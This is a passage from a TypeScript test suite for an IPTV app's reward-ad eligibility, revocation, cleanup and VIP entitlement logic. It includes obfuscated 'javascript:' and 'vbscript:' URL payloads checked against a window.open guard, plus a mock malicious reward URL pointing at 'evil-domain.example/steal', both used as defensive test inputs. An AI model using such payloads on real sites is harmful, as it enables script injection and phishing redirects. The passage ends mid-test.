    // Unrevoke via admin endpoint -> restores future eligibility, while old revoked token stays dead!
    const unrevRes = await fetch(`${baseUrl}/admin/rewards/unrevoke`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-admin-token': adminToken },
      body: JSON.stringify({ deviceHash: hashA }),
    });
    assert.equal(unrevRes.status, 200);
    assert.equal(checkEntitlement({ token: oldToken, deviceId: devA }).ok, false);

    const statusRestored = await fetch(`${baseUrl}/api/rewards/status?deviceId=${encodeURIComponent(devA)}`);
    assert.equal(statusRestored.status, 200);
    const statusRestoredJson = (await statusRestored.json()) as any;
    assert.equal(statusRestoredJson.data.eligible, true);
    assert.equal(statusRestoredJson.data.blacklisted, false);

    // Stale (>10m) open session rejected with 410 session_expired on postback AND persisted as expired
    const st2 = await fetch(`${baseUrl}/api/rewards/start`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ deviceId: devA, network: 'monetag' }),
    });
    assert.equal(st2.status, 200);
    const n2 = ((await st2.json()) as any).nonce;
    run(
      'UPDATE reward_sessions SET created_at = ? WHERE nonce = ?',
      new Date(Date.now() - 15 * 60_000).toISOString(),
      n2
    );
    const pbStale = await fetch(`${baseUrl}/api/rewards/postback`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'x-postback-secret': 'monetag-postback-test-secret',
      },
      body: JSON.stringify({ nonce: n2 }),
    });
    assert.equal(pbStale.status, 410);
    assert.equal(((await pbStale.json()) as any).error.code, 'session_expired');
    const staleRow = get('SELECT status FROM reward_sessions WHERE nonce = ?', n2) as any;
    assert.equal(staleRow.status, 'expired');

    // Automated server cleanup: expires stale >10m sessions, lifts expired temp bans, prunes >7d expired noise
    const devTemp = 'temp-ban-device-0045';
    const hashTemp = hashDevice(devTemp);
    run('DELETE FROM reward_sessions WHERE device_hash = ?', hashTemp);
    run('DELETE FROM blacklisted_devices WHERE device_hash = ?', hashTemp);
    blacklistDevice({
      deviceHash: hashTemp,
      reason: 'temp_cooldown',
      expiresAt: new Date(Date.now() - 5_000).toISOString(),
    });
    const staleOpenNonce = 'bbbb1111cccc2222dddd3333eeee4444';
    const veryOldNonce = 'cccc1111dddd2222eeee3333ffff4444';
    run(
      `INSERT INTO reward_sessions(nonce, device_hash, ip_hash, network, created_at, status)
       VALUES (?, ?, 'ip1', 'monetag', ?, 'started')`,
      staleOpenNonce,
      hashTemp,
      new Date(Date.now() - 12 * 60_000).toISOString()
    );
    run(
      `INSERT INTO reward_sessions(nonce, device_hash, ip_hash, network, created_at, status)
       VALUES (?, ?, 'ip1', 'monetag', ?, 'expired')`,
      veryOldNonce,
      hashTemp,
      new Date(Date.now() - 10 * 86_400_000).toISOString()
    );

    const cleanupStats = cleanupExpiredRewardArtifacts({ retentionDays: 7 });
    assert.equal(cleanupStats.autoLiftedBans >= 1, true);
    assert.equal(cleanupStats.expiredRewardSessions >= 1, true);
    assert.equal(cleanupStats.prunedOldSessions >= 1, true);
    assert.equal((get('SELECT status FROM reward_sessions WHERE nonce = ?', staleOpenNonce) as any).status, 'expired');
    assert.equal(get('SELECT id FROM reward_sessions WHERE nonce = ?', veryOldNonce), undefined);
  } finally {
    await new Promise<void>((resolve) => srv.close(() => resolve()));
  }

  // 4. Client ad-gate.js & rewardAds.js automated cleanup + refined URL scheme blocking
  const adGateSource = fs.readFileSync(path.join(process.cwd(), 'public/ad-gate.js'), 'utf8');
  const rewardAdsSource = fs.readFileSync(path.join(process.cwd(), 'public/rewardAds.js'), 'utf8');
  const pastExp = new Date(Date.now() - 60_000).toISOString();
  const futureExp = new Date(Date.now() + 86_400_000).toISOString();

  // Case A: Expired reward entitlement & stale sponsor/daily artifacts auto-cleaned on boot -> gate enters 'free' cleanly
  const gateStore = new Map<string, string>([
    ['mrs_device_id', 'cleanup-client-device-01'],
    ['mrs_vip_entitlement', JSON.stringify({ kind: 'reward', plan: 'reward1h', token: 'exp-rew-tok', expiresAt: pastExp })],
    ['mrs_vip_ads_hint', JSON.stringify({ expiresAt: pastExp })],
    ['shahintv_adfree_activation', JSON.stringify({ isActive: true, code: 'REWARD_1H_VIP', expiryDate: pastExp })],
    ['mrs_sponsor_reward_state', JSON.stringify({ active: true, status: 'active', expiresAt: pastExp })],
    ['mrs_daily_pass', JSON.stringify({ passToken: 'old-daily', expiresAt: pastExp })],
  ]);
  const listeners: Record<string, Array<(e?: any) => void>> = {};
  const openedUrls: string[] = [];
  const docElAttrs: Record<string, string> = {};
  class MockElement {
    tagName: string;
    attributes: Array<{ name: string; value: string }> = [];
    children: any[] = [];
    parentNode: any = null;
    href = '';
    src = '';
    constructor(tag = 'div') {
      this.tagName = tag;
    }
    setAttribute(n: string, v: string) {
      docElAttrs[n] = v;
    }
    getAttribute(n: string) {
      return docElAttrs[n] ?? null;
    }
    appendChild(c: any) {
      this.children.push(c);
      return c;
    }
    insertBefore(c: any) {
      this.children.push(c);
      return c;
    }
    closest() {
      return null;
    }
  }

  const gateSb: any = {
    console,
    Date,
    Math,
    JSON,
    Promise,
    Error,
    parseInt,
    decodeURIComponent,
    URL,
    setTimeout: () => 1,
    clearTimeout: () => {},
    CustomEvent: class CustomEvent {
      type: string;
      detail: any;
      constructor(t: string, o?: any) {
        this.type = t;
        this.detail = o?.detail;
      }
    },
    addEventListener: (ev: string, fn: (e?: any) => void) => {
      (listeners[ev] ||= []).push(fn);
    },
    dispatchEvent: (ev: any) => {
      for (const fn of listeners[ev?.type] || []) fn(ev);
      return true;
    },
    Element: MockElement,
    localStorage: {
      get length() {
        return gateStore.size;
      },
      key: (i: number) => Array.from(gateStore.keys())[i] ?? null,
      getItem: (k: string) => (gateStore.has(k) ? gateStore.get(k)! : null),
      setItem: (k: string, v: string) => gateStore.set(k, String(v)),
      removeItem: (k: string) => gateStore.delete(k),
    },
    open: (url: string) => {
      openedUrls.push(String(url));
      return {};
    },
    navigator: {},
    fetch: async () => ({ ok: true, status: 200, json: async () => ({ ok: true, data: { active: false } }) }),
    document: {
      readyState: 'complete',
      cookie: 'mrs_vip_active=1',
      documentElement: new MockElement('html'),
      head: new MockElement('head'),
      body: new MockElement('body'),
      createElement: (t: string) => new MockElement(t),
      createTextNode: (t: string) => ({ textContent: t }),
      getElementById: () => null,
      querySelectorAll: () => [],
      addEventListener: () => {},
    },
  };
  gateSb.window = gateSb;
  vm.runInNewContext(adGateSource, gateSb, { filename: 'ad-gate.js' });

  assert.equal(gateSb.MRS_ADS.state(), 'free');
  assert.equal(gateStore.has('mrs_vip_entitlement'), false);
  assert.equal(gateStore.has('mrs_vip_ads_hint'), false);
  assert.equal(gateStore.has('shahintv_adfree_activation'), false);
  assert.equal(gateStore.has('mrs_sponsor_reward_state'), false);
  assert.equal(gateStore.has('mrs_daily_pass'), false);

  // Double-encoded & HTML entity obfuscated javascript:/vbscript: schemes blocked by window.open guard
  assert.equal(gateSb.open('%256aavascript:alert(1)'), null);
  assert.equal(gateSb.open('javascript&#58;alert(1)'), null);
  assert.equal(gateSb.open('&#x76;bscript&colon;msgbox(1)'), null);
  assert.ok(gateSb.open('https://example.com/watch'));
  assert.equal(openedUrls.length, 1);

  // Case B: rewardAds.js auto-cleans expired/revoked reward keys while preserving valid paid VIP
  const paidVipStore = new Map<string, string>([
    ['mrs_device_id', 'paid-vip-device-45'],
    ['mrs_reward_revoked', '1'],
    ['mrs_vip_entitlement', JSON.stringify({ active: true, kind: 'vip', plan: '1m', token: 'paid-vip-tok', expiresAt: futureExp })],
    ['shahintv_adfree_activation', JSON.stringify({ isActive: true, code: 'REWARD_1H_VIP', expiryDate: futureExp })],
    ['mrs_sponsor_reward_state', JSON.stringify({ active: true, status: 'active', expiresAt: futureExp })],
    ['mrs_reward_just_unlocked', '1'],
  ]);
  const rListeners: Record<string, Array<(e?: any) => void>> = {};
  const paidRewardSb: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, URL,
    setTimeout: () => 1, clearTimeout: () => {},
    CustomEvent: class CustomEvent { type: string; constructor(t: string) { this.type = t; } },
    addEventListener: (ev: string, fn: (e?: any) => void) => { (rListeners[ev] ||= []).push(fn); },
    dispatchEvent: (ev: any) => { for (const fn of rListeners[ev?.type] || []) fn(ev); return true; },
    MRS_AD_STATE: 'vip',
    MRS_ADS_CONFIG: { apiBaseUrl: '' },
    __MRS_ADS_SERVER_CONFIG: {},
    MRS_ADS: { state: () => 'vip', isVip: () => true },
    localStorage: {
      getItem: (k: string) => (paidVipStore.has(k) ? paidVipStore.get(k)! : null),
      setItem: (k: string, v: string) => paidVipStore.set(k, String(v)),
      removeItem: (k: string) => paidVipStore.delete(k),
    },
    document: {
      readyState: 'complete',
      cookie: 'mrs_vip_active=1',
      documentElement: { getAttribute: () => 'vip' },
      addEventListener: () => {},
    },
  };
  paidRewardSb.window = paidRewardSb;
  vm.runInNewContext(rewardAdsSource, paidRewardSb, { filename: 'rewardAds.js' });

  assert.equal(paidVipStore.has('mrs_vip_entitlement'), true);
  assert.equal(paidVipStore.has('shahintv_adfree_activation'), false);
  assert.equal(paidVipStore.has('mrs_sponsor_reward_state'), false);
  assert.equal(paidVipStore.has('mrs_reward_just_unlocked'), false);
});

test('46. Consolidated reward entitlement, historical artifact cleanup, admin cleanup endpoint, and unified client delegation', async () => {
  const {
    hashDevice,
    blacklistDevice,
    unblacklistDevice,
    cleanupExpiredRewardArtifacts,
    evaluateRewardDeviceEligibility,
    maybeCleanupExpiredRewardArtifacts,
  } = await import('../server/mrs-iptv-backend/src/redeem.js');

  const app = express();
  app.use(express.json());
  app.use(createAdsRouter());
  const srv = await new Promise<http.Server>((resolve) => {
    const s = app.listen(0, '127.0.0.1', () => resolve(s));
  });
  const port = (srv.address() as any).port;
  const baseUrl = `http://127.0.0.1:${port}`;

  try {
    // 1. Consolidated eligibility matches /api/rewards/status & /api/rewards/start across cooldown & revocation
    const devCool = 'consolidated-elig-dev-46';
    const hashCool = hashDevice(devCool);
    run('DELETE FROM reward_sessions WHERE device_hash = ?', hashCool);
    run('DELETE FROM reward_grants WHERE device_hash = ?', hashCool);
    run('DELETE FROM blacklisted_devices WHERE device_hash = ?', hashCool);

    const recentExpIso = new Date(Date.now() - 10 * 60_000).toISOString();
    const recentGrantedIso = new Date(Date.now() - 70 * 60_000).toISOString();
    run(
      `INSERT INTO reward_grants(device_hash, ip_hash, network, granted_at, expires_at)
       VALUES (?, 'ip-cool-46', 'monetag', ?, ?)`,
      hashCool,
      recentGrantedIso,
      recentExpIso
    );

    const directElig = evaluateRewardDeviceEligibility({
      deviceHash: hashCool,
      ipHash: 'ip-cool-46',
      rewardsCfg: { cooldownMinutes: 180, maxPerDevicePerDay: 3, maxPerIpPerDay: 6 },
      rewardEnabled: true,
      activeVip: false,
    });
    assert.equal(directElig.eligible, false);
    assert.equal(directElig.reason, 'reward_cooldown');
    assert.equal(directElig.cooldownMinutes > 100, true);

    const statusCool = await fetch(`${baseUrl}/api/rewards/status?deviceId=${encodeURIComponent(devCool)}`);
    assert.equal(statusCool.status, 200);
    const statusCoolJson = (await statusCool.json()) as any;
    assert.equal(statusCoolJson.data.eligible, false);
    assert.equal(statusCoolJson.data.reason, 'reward_cooldown');

    const startCool = await fetch(`${baseUrl}/api/rewards/start`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ deviceId: devCool, network: 'monetag' }),
    });
    assert.equal(startCool.status, 429);
    assert.equal(((await startCool.json()) as any).error.code, 'reward_cooldown');

    // Revoking immediately overrides cooldown in consolidated eligibility, and unrevoking restores eligibility
    blacklistDevice({ deviceHash: hashCool, reason: 'test_consolidation_46' });
    const statusRev = await fetch(`${baseUrl}/api/rewards/status?deviceId=${encodeURIComponent(devCool)}`);
    assert.equal(((await statusRev.json()) as any).data.reason, 'device_revoked');
    unblacklistDevice(hashCool, 'test-admin');
    const statusUnrev = await fetch(`${baseUrl}/api/rewards/status?deviceId=${encodeURIComponent(devCool)}`);
    const statusUnrevJson = (await statusUnrev.json()) as any;
    assert.equal(statusUnrevJson.data.eligible, true);
    assert.equal(statusUnrevJson.data.reason, null);

    // 2. Enhanced cleanup: expires expired daily_passes (preserving recent fail grant), prunes >90d artifacts, respects audit safety
    const nowMs = Date.now();
    const old120dMs = nowMs - 120 * 86_400_000;
    const old120dIso = new Date(old120dMs).toISOString();
    const expiredDailyHash = hashDevice('expired-daily-pass-dev-46');
    const ancientHash = hashDevice('ancient-cleanup-dev-46');
    const grantBoundLiftHash = hashDevice('grant-bound-lifted-dev-46');

    for (const h of [expiredDailyHash, ancientHash, grantBoundLiftHash]) {
      run('DELETE FROM daily_passes WHERE device_hash = ?', h);
      run('DELETE FROM daily_ad_sessions WHERE device_hash = ?', h);
      run('DELETE FROM reward_sessions WHERE device_hash = ?', h);
      run('DELETE FROM reward_grants WHERE device_hash = ?', h);
      run('DELETE FROM blacklisted_devices WHERE device_hash = ?', h);
    }

    // Expired daily pass with recent 2-day-old last_fail_grant_at should clear pass_expires_at -> 0 but keep fail_grant row
    run(
      `INSERT INTO daily_passes(device_hash, ip_hash, day, ads_done, started_at, pass_expires_at, fail_grants_used, last_fail_grant_at, updated_at)
       VALUES (?, 'ip-dp-46', '2026-01-01', 1, ?, ?, 1, ?, ?)`,
      expiredDailyHash,
      nowMs - 2 * 86_400_000,
      nowMs - 5_000,
      nowMs - 2 * 86_400_000,
      nowMs - 2 * 86_400_000
    );

    // >120d ancient claimed/completed sessions, expired grant, ancient daily_pass, and unlinked lifted blacklist should be pruned
    run(
      `INSERT INTO reward_sessions(nonce, device_hash, ip_hash, network, created_at, claimed_at, status)
       VALUES ('dddd1111eeee2222ffff3333aaaa4444', ?, 'ip-anc-46', 'monetag', ?, ?, 'claimed')`,
      ancientHash,
      old120dIso,
      old120dIso
    );
    run(
      `INSERT INTO daily_ad_sessions(nonce, device_hash, ip_hash, day, trigger_type, created_at, min_watch_ms, completed_at, status)
       VALUES ('eeee1111ffff2222aaaa3333bbbb4444', ?, 'ip-anc-46', '2025-01-01', 'first_play', ?, 5000, ?, 'completed')`,
      ancientHash,
      old120dMs,
      old120dMs
    );
    run(
      `INSERT INTO reward_grants(device_hash, ip_hash, network, granted_at, expires_at)
       VALUES (?, 'ip-anc-46', 'monetag', ?, ?)`,
      ancientHash,
      old120dIso,
      old120dIso
    );
    run(
      `INSERT INTO daily_passes(device_hash, ip_hash, day, ads_done, started_at, pass_expires_at, updated_at)
       VALUES (?, 'ip-anc-46', '2025-01-01', 1, ?, 0, ?)`,
      ancientHash,
      old120dMs,
      old120dMs
    );
    run(
      `INSERT INTO blacklisted_devices(device_hash, reason, source, blacklisted_at, lifted_at)
       VALUES (?, 'old_temp', 'admin', ?, ?)`,
      ancientHash,
      old120dIso,
      old120dIso
    );

    // Lifted blacklist linked to a RECENT revoked grant (30 days old) MUST stay to keep unblacklist audit integrity
    const recent30dIso = new Date(nowMs - 30 * 86_400_000).toISOString();
    run(
      `INSERT INTO reward_grants(device_hash, ip_hash, network, granted_at, expires_at, revoked_at)
       VALUES (?, 'ip-keep-46', 'monetag', ?, ?, ?)`,
      grantBoundLiftHash,
      recent30dIso,
      recent30dIso,
      recent30dIso
    );
    run(
      `INSERT INTO blacklisted_devices(device_hash, reason, source, blacklisted_at, lifted_at)
       VALUES (?, 'old_lifted', 'admin', ?, ?)`,
      grantBoundLiftHash,
      old120dIso,
      old120dIso
    );

    // Trigger via admin endpoint (and verify auth + validation)
    const unauthCleanup = await fetch(`${baseUrl}/api/admin/rewards/cleanup`, { method: 'POST' });
    assert.equal(unauthCleanup.status, 401);

    const badCleanup = await fetch(`${baseUrl}/api/admin/rewards/cleanup`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'x-admin-token': 'test-admin-secret-123',
      },
      body: JSON.stringify({ artifactRetentionDays: 2 }),
    });
    assert.equal(badCleanup.status, 400);

    const cleanupRes = await fetch(`${baseUrl}/api/admin/rewards/cleanup`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'x-admin-token': 'test-admin-secret-123',
      },
      body: JSON.stringify({ retentionDays: 7, artifactRetentionDays: 90 }),
    });
    assert.equal(cleanupRes.status, 200);
    const cleanupJson = (await cleanupRes.json()) as any;
    assert.equal(cleanupJson.ok, true);
    assert.equal(cleanupJson.data.expiredDailyPasses >= 1, true);
    assert.equal(cleanupJson.data.prunedOldArtifacts >= 4, true);

    const dpRow = get('SELECT pass_expires_at, last_fail_grant_at FROM daily_passes WHERE device_hash = ?', expiredDailyHash) as any;
    assert.equal(dpRow.pass_expires_at, 0);
    assert.ok(dpRow.last_fail_grant_at > 0);

    assert.equal(get('SELECT id FROM reward_sessions WHERE device_hash = ?', ancientHash), undefined);
    assert.equal(get('SELECT id FROM daily_ad_sessions WHERE device_hash = ?', ancientHash), undefined);
    assert.equal(get('SELECT id FROM reward_grants WHERE device_hash = ?', ancientHash), undefined);
    assert.equal(get('SELECT day FROM daily_passes WHERE device_hash = ?', ancientHash), undefined);
    assert.equal(get('SELECT device_hash FROM blacklisted_devices WHERE device_hash = ?', ancientHash), undefined);
    // Grant-bound lifted blacklist entry stays intact until its grant is pruned
    assert.ok(get('SELECT device_hash FROM blacklisted_devices WHERE device_hash = ?', grantBoundLiftHash));

    // Throttled opportunistic cleanup skips immediate repeat inside minIntervalMs
    assert.equal(maybeCleanupExpiredRewardArtifacts({ minIntervalMs: 300_000, nowMs: Date.now() }), null);
    assert.ok(cleanupExpiredRewardArtifacts({ retentionDays: 7, artifactRetentionDays: 90 }));
  } finally {
    await new Promise<void>((resolve) => srv.close(() => resolve()));
  }

  // 3. Shared browser MRS_ENTITLEMENT API + rewardAds.js delegation + visibilitychange cleanup + TS rewardEntitlement.ts
  const pastExp = new Date(Date.now() - 60_000).toISOString();
  const futureExp = new Date(Date.now() + 86_400_000).toISOString();
  const sharedStore = new Map<string, string>([
    ['mrs_device_id', 'unified-entitlement-dev-46'],
    ['mrs_vip_entitlement', JSON.stringify({ active: true, kind: 'vip', plan: '1m', token: 'paid-tok-46', expiresAt: futureExp })],
    ['shahintv_adfree_activation', JSON.stringify({ isActive: true, code: 'REWARD_1H_VIP', expiryDate: pastExp })],
    ['mrs_sponsor_reward_state', JSON.stringify({ active: true, status: 'active', expiresAt: pastExp })],
  ]);
  const winListeners: Record<string, Array<(e?: any) => void>> = {};
  const docListeners: Record<string, Array<(e?: any) => void>> = {};
  class MockEl {
    tagName: string;
    attributes: Record<string, string> = {};
    constructor(tag = 'div') {
      this.tagName = tag;
    }
    setAttribute(k: string, v: string) {
      this.attributes[k] = String(v);
    }
    getAttribute(k: string) {
      return this.attributes[k] ?? null;
    }
    appendChild(c: any) {
      return c;
    }
    insertBefore(c: any) {
      return c;
    }
    closest() {
      return null;
    }
  }
  const sharedSb: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, decodeURIComponent, URL,
    setTimeout: () => 1, clearTimeout: () => {},
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: (ev: string, fn: (e?: any) => void) => { (winListeners[ev] ||= []).push(fn); },
    dispatchEvent: (ev: any) => { for (const fn of winListeners[ev?.type] || []) fn(ev); return true; },
    Element: MockEl,
    navigator: {},
    localStorage: {
      get length() { return sharedStore.size; },
      key: (i: number) => Array.from(sharedStore.keys())[i] ?? null,
      getItem: (k: string) => (sharedStore.has(k) ? sharedStore.get(k)! : null),
      setItem: (k: string, v: string) => sharedStore.set(String(k), String(v)),
      removeItem: (k: string) => sharedStore.delete(String(k)),
    },
    fetch: async () => ({ ok: true, status: 200, json: async () => ({ ok: true, data: { active: true, expiresAt: futureExp } }) }),
    document: {
      readyState: 'complete',
      visibilityState: 'visible',
      cookie: '',
      documentElement: new MockEl('html'),
      head: new MockEl('head'),
      body: new MockEl('body'),
      createElement: (t: string) => new MockEl(t),
      createTextNode: (t: string) => ({ textContent: t }),
      getElementById: () => null,
      querySelectorAll: () => [],
      addEventListener: (ev: string, fn: (e?: any) => void) => { (docListeners[ev] ||= []).push(fn); },
    },
  };
  sharedSb.window = sharedSb;
  vm.runInNewContext(adGateSource, sharedSb, { filename: 'ad-gate.js' });
  vm.runInNewContext(rewardAdsSource, sharedSb, { filename: 'rewardAds.js' });

  assert.equal(typeof sharedSb.MRS_ENTITLEMENT, 'object');
  assert.equal(typeof sharedSb.MRS_ENTITLEMENT.cleanup, 'function');
  assert.equal(sharedStore.has('mrs_vip_entitlement'), true);
  assert.equal(sharedStore.has('shahintv_adfree_activation'), false);
  assert.equal(sharedStore.has('mrs_sponsor_reward_state'), false);

  // visibilitychange triggers automated cleanup across tabs
  sharedStore.set('mrs_daily_pass', JSON.stringify({ passToken: 'expired-dp', expiresAt: pastExp }));
  for (const fn of docListeners['visibilitychange'] || []) fn();
  assert.equal(sharedStore.has('mrs_daily_pass'), false);

  // TypeScript rewardEntitlement.ts preserves referral & paid VIP while expiring 1h reward artifacts + firing one-time notice
  const { cleanupExpiredOrRevokedRewardArtifacts } = await import('../src/lib/rewardEntitlement.js');
  const origWin = (globalThis as any).window;
  const origDoc = (globalThis as any).document;
  const origLs = (globalThis as any).localStorage;
  const origCustomEvent = (globalThis as any).CustomEvent;
  const tsStore = new Map<string, string>([
    ['shahintv_adfree_activation', JSON.stringify({ isActive: true, code: 'REWARD_1H_VIP', expiryDate: pastExp, durationMonths: 0 })],
    ['mrs_vip_entitlement', JSON.stringify({ kind: 'reward', plan: 'reward1h', token: 'old-rew', expiresAt: pastExp })],
    ['mrs_vip_ads_hint', JSON.stringify({ expiresAt: pastExp })],
  ]);
  const dispatched: string[] = [];
  try {
    (globalThis as any).CustomEvent = class CustomEvent { type: string; constructor(t: string) { this.type = t; } };
    (globalThis as any).localStorage = {
      getItem: (k: string) => (tsStore.has(k) ? tsStore.get(k)! : null),
      setItem: (k: string, v: string) => tsStore.set(k, String(v)),
      removeItem: (k: string) => tsStore.delete(k),
    };
    (globalThis as any).document = { cookie: '' };
    (globalThis as any).window = {
      dispatchEvent: (ev: any) => { dispatched.push(ev?.type); return true; },
    };

    const res = cleanupExpiredOrRevokedRewardArtifacts({ markFirstTime1hExpiryTip: true });
    assert.equal(res.expiredTemp1hVip, true);
    assert.equal(res.cleanedCount >= 2, true);
    assert.equal(tsStore.has('shahintv_adfree_activation'), false);
    assert.equal(tsStore.has('mrs_vip_entitlement'), false);
    assert.equal(tsStore.has('mrs_vip_ads_hint'), false);
    assert.equal(dispatched.includes('mrs_1h_vip_expired_first_time'), true);
  } finally {
    (globalThis as any).window = origWin;
    (globalThis as any).document = origDoc;
    (globalThis as any).localStorage = origLs;
    (globalThis as any).CustomEvent = origCustomEvent;
  }
});

test('47. Reward ad validation helpers, session cleanup lifecycle, MRS_ENTITLEMENT external overrides, and daily stale session expiry', async () => {
  const { hashDevice, expireStaleDailySessionIfNeeded } = await import('../server/mrs-iptv-backend/src/redeem.js');
  const adGateSource = fs.readFileSync(path.join(process.cwd(), 'public/ad-gate.js'), 'utf8');
  const rewardAdsSource = fs.readFileSync(path.join(process.cwd(), 'public/rewardAds.js'), 'utf8');
  const {
    validateRewardAd,
    validateEntitlementRecord,
    validateSponsorRewardRecord,
    validateAdFreeActivationRecord,
    cleanupRewardSessionArtifacts,
  } = await import('../src/lib/rewardEntitlement.js');
  const { detectClientVipState } = await import('../src/lib/mrsVip.js');

  // 1. Pre-load & runtime external overrides via window.MRS_ENTITLEMENT across ad-gate.js + rewardAds.js
  const futureExp = new Date(Date.now() + 3600_000).toISOString();
  const pastExp = new Date(Date.now() - 60_000).toISOString();
  const store = new Map<string, string>([
    ['mrs_device_id', 'override-test-device-47'],
    ['mrs_reward_just_unlocked', '1'],
    ['mrs_reward_expired_notice_pending', '120'],
    ['mrs_reward_cooldown_until', String(Date.now() - 5000)],
  ]);

  let preOverrideValidateCalled = 0;
  let customHookCleared = 0;
  const intervalFns: Array<() => void> = [];
  const winListeners: Record<string, Array<(e?: any) => void>> = {};
  let removedModalCount = 0;
  const modalNode: any = {
    id: 'mrs-reward-verify-modal',
    parentNode: {
      removeChild: () => {
        removedModalCount += 1;
        modalNode.parentNode = null;
      },
    },
  };

  class MockEl {
    tagName: string;
    attributes: Record<string, string> = {};
    constructor(tag = 'div') { this.tagName = tag; }
    setAttribute(k: string, v: string) { this.attributes[k] = String(v); }
    getAttribute(k: string) { return this.attributes[k] ?? null; }
    appendChild(c: any) { return c; }
    insertBefore(c: any) { return c; }
    closest() { return null; }
  }

  let startPayloadOverride: any = null;
  const sb: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, decodeURIComponent, URL, isNaN, isFinite,
    setTimeout: () => 1,
    clearTimeout: () => {},
    setInterval: (fn: () => void) => {
      intervalFns.push(fn);
      return { id: intervalFns.length, unref: () => {} };
    },
    clearInterval: () => {},
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: (ev: string, fn: (e?: any) => void) => { (winListeners[ev] ||= []).push(fn); },
    dispatchEvent: (ev: any) => { for (const fn of winListeners[ev?.type] || []) fn(ev); return true; },
    Element: MockEl,
    navigator: {},
    MRS_ADS_CONFIG: { apiBaseUrl: '', monetag: { rewarded: { enabled: true, url: 'https://uplcm.com/4/9912130' } } },
    __MRS_ADS_SERVER_CONFIG: { monetag: { rewardedEnabled: true }, rewards: { anyRewardedAvailable: true, cooldownMinutes: 180 } },
    MRS_ENTITLEMENT: {
      // Pre-load override preserved by ad-gate.js
      validateEntitlementRecord: (ent: any, opts?: any) => {
        preOverrideValidateCalled += 1;
        return sb.MRS_ENTITLEMENT.defaults.validateEntitlementRecord(ent, opts);
      },
    },
    localStorage: {
      get length() { return store.size; },
      key: (i: number) => Array.from(store.keys())[i] ?? null,
      getItem: (k: string) => (store.has(k) ? store.get(k)! : null),
      setItem: (k: string, v: string) => store.set(String(k), String(v)),
      removeItem: (k: string) => store.delete(String(k)),
    },
    fetch: async (u: string) => {
      if (u.includes('/api/rewards/start') && startPayloadOverride) {
        return { ok: true, status: 200, json: async () => ({ ok: true, data: startPayloadOverride }) };
      }
      return { ok: true, status: 200, json: async () => ({ ok: true, data: { active: false } }) };
    },
    document: {
      readyState: 'complete',
      visibilityState: 'visible',
      cookie: '',
      documentElement: new MockEl('html'),
      head: new MockEl('head'),
      body: new MockEl('body'),
      createElement: (t: string) => new MockEl(t),
      createTextNode: (t: string) => ({ textContent: t }),
      getElementById: (id: string) => (id === 'mrs-reward-verify-modal' && modalNode.parentNode ? modalNode : null),
      querySelectorAll: () => [],
      addEventListener: () => {},
    },
  };
  sb.window = sb;

  vm.runInNewContext(adGateSource, sb, { filename: 'ad-gate.js' });
  vm.runInNewContext(rewardAdsSource, sb, { filename: 'rewardAds.js' });

  // Pre-load override survived initialization and was honored during cleanup
  assert.equal(typeof sb.MRS_ENTITLEMENT.override, 'function');
  assert.equal(typeof sb.MRS_ENTITLEMENT.resetOverrides, 'function');
  assert.equal(typeof sb.MRS_ENTITLEMENT.defaults, 'object');
  assert.equal(typeof sb.MRS_ENTITLEMENT.cleanupSession, 'function');
  assert.equal(typeof sb.MRS_ENTITLEMENT.validateRewardAd, 'function');

  // Expired cooldown & unlocked artifact cleaned automatically on boot
  assert.equal(store.has('mrs_reward_just_unlocked'), false);
  assert.equal(store.has('mrs_reward_cooldown_until'), false);

  // Register custom session cleanup hook + invoke cleanupSession directly
  const unregisterHook = sb.MRS_ENTITLEMENT.registerSessionCleanupHook(() => {
    customHookCleared += 1;
  });
  store.set('mrs_reward_just_unlocked', '1');
  store.set('mrs_ads_expired_notice', '1');
  const sessRes = sb.MRS_REWARD_ADS.cleanupSession({
    clearExpiredNotice: true,
    clearAdExpiredNotice: true,
    closeModal: true,
  });
  assert.equal(sessRes.cleanedCount >= 3, true);
  assert.equal(customHookCleared, 1);
  assert.equal(removedModalCount, 1);
  assert.equal(store.has('mrs_reward_expired_notice_pending'), false);
  assert.equal(store.has('mrs_ads_expired_notice'), false);
  unregisterHook();

  // Check pre-load override runs during validateEntitlementRecord
  sb.MRS_ENTITLEMENT.validateEntitlementRecord({ kind: 'vip', plan: '1m', token: 'abc', expiresAt: futureExp });
  assert.equal(preOverrideValidateCalled >= 1, true);

  // Runtime MRS_ENTITLEMENT.override(...) is honored by both ad-gate.js & rewardAds.js, and resetOverrides restores defaults
  let customValidateAdCalls = 0;
  sb.MRS_ENTITLEMENT.override({
    validateRewardAd: (payload: any, opts: any) => {
      customValidateAdCalls += 1;
      if (payload && payload.forceCustomReject) {
        return { valid: false, reason: 'custom_override_reject', normalizedUrl: null };
      }
      return sb.MRS_ENTITLEMENT.defaults.validateRewardAd(payload, opts);
    },
  });
  assert.equal(
    sb.MRS_REWARD_ADS.validateRewardAd({ network: 'monetag', nonce: 'a'.repeat(32), minWatchMs: 5000, forceCustomReject: true }).reason,
    'custom_override_reject'
  );
  assert.equal(customValidateAdCalls, 1);

  // Even direct mutation on window.MRS_ENTITLEMENT works cleanly and resetOverrides clears everything
  sb.MRS_ENTITLEMENT.resetOverrides();
  assert.equal(
    sb.MRS_REWARD_ADS.validateRewardAd({ network: 'monetag', nonce: 'a'.repeat(32), minWatchMs: 5000, forceCustomReject: true }).valid,
    true
  );

  // Malicious server /api/rewards/start session rejected by validateRewardAd inside startAndWatch
  startPayloadOverride = {
    network: 'monetag',
    nonce: 'a'.repeat(32),
    minWatchMs: 5000,
    rewardUrl: 'https://evil-domain.example/steal',
  };
  await assert.rejects(
    sb.MRS_REWARD_ADS.startAndWatch('monetag'),
    (err: any) => err?.code === 'invalid_reward_session'
  );

  // Guarded focus & periodic interval lifecycle sweep automatically purges expired sponsor reward artifacts
